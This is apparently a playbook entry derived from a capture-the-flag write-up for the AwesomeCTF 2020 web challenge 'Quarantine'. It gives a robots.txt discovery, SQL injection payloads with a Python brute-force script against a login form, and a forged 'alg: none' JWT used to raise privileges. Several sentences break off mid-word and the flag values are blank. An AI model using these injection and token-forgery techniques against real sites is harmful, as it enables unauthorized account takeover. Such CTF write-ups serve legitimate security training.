# Quarantine

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-396C56D5748FAE52`
> Repository: apoirrier/CTFs-writeups
> Original path: AwesomeCTF2020/Web/Quarantine.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/AwesomeCTF2020/Web/Quarantine.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** AwesomeCTF 2020
**Difficulty:** 

## Description

We think there's a file they don't want people to see hidden somewhere! See if you can find it, it's gotta be on their webapp somewhere... Given the description, I go see the robots.txt file. Here is its content: So let's go to /admin-stash, I get the flag. Flag:

## Concept

Reproduce the documented solution for Quarantine and recover the flag.

## Objective

Reproduce the documented solution for Quarantine and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Hidden Information
- Quarantine
- Getting Admin

## Tools

python, strings, file

## Phases

### analysis: Hidden Information

We think there's a file they don't want people to see hidden somewhere! See if you can find it, it's gotta be on their webapp somewhere... Given the description, I go see the robots.txt file. Here is its content: So let's go to /admin-stash, I get the flag. Flag:

**Expected:** User-Agent: *
Disallow: /admin-stash

### analysis: Quarantine

See if you can get access to an account on the webapp. The objective is to get access to a regular account on the webapp. Sadly, signup is not working. So let's try to get access to an account. In the form, I input admin as a username, and try a simple SQL injection with the following password: ' OR '1'='1. And it kind of work, as I don't get Incorrect login or password but I get another error message: It seems that in the SQL injection, the username disappears... So now I try to login using in

```python
import requests

url = "http://{target_ip}:62277/sign-in"
headers = {"Connection": "keep-alive", 
"Cache-Control": "max-age=0", 
"Upgrade-Insecure-Requests": "1", 
"Origin": "http://{target_ip}:62277", 
"Content-Type": "application/x-www-form-urlencoded", 
"Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9", 
"Referer": "http://{target_ip}:62277/sign-in", 
}

def send(password):
    data = "user=admin&pass={}".format(password)
    r = requests.post(url, headers=headers, data=data)
    if "Invalid" in r.text:
        return None
    return r.text

for c in "abcdefghijklmnopqrstuvwxyz":
    answ = send("' OR username LIKE '{}%".format(c))
    if answ is not None:
        print(c)
        print(answ)
```

### analysis: Getting Admin

See if you can get an admin account. Last but not least, we need to get an admin account. To distinguish between regular and admin accounts, cookies are probably used, so let's check them. Here we can see an authentication cookie. It looks like base64, with 2 commas, so this is probably a jwt token. Let's translate it using jwt.io. This is a jwt authentication cookie, and we would like to upgrade privilege. However, we do not have the signing secret, so we will not be able to modify and verify t

**Expected:** ewogICJ0eXAiOiAiSldUIiwKICAiYWxnIjogIm5vbmUiCn0.ewogICJ1c2VyIjogIkpvaG4iLAogICJwcml2aWxlZ2UiOiAyCn0.

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `AwesomeCTF2020/Web/Quarantine.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/AwesomeCTF2020/Web/Quarantine.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
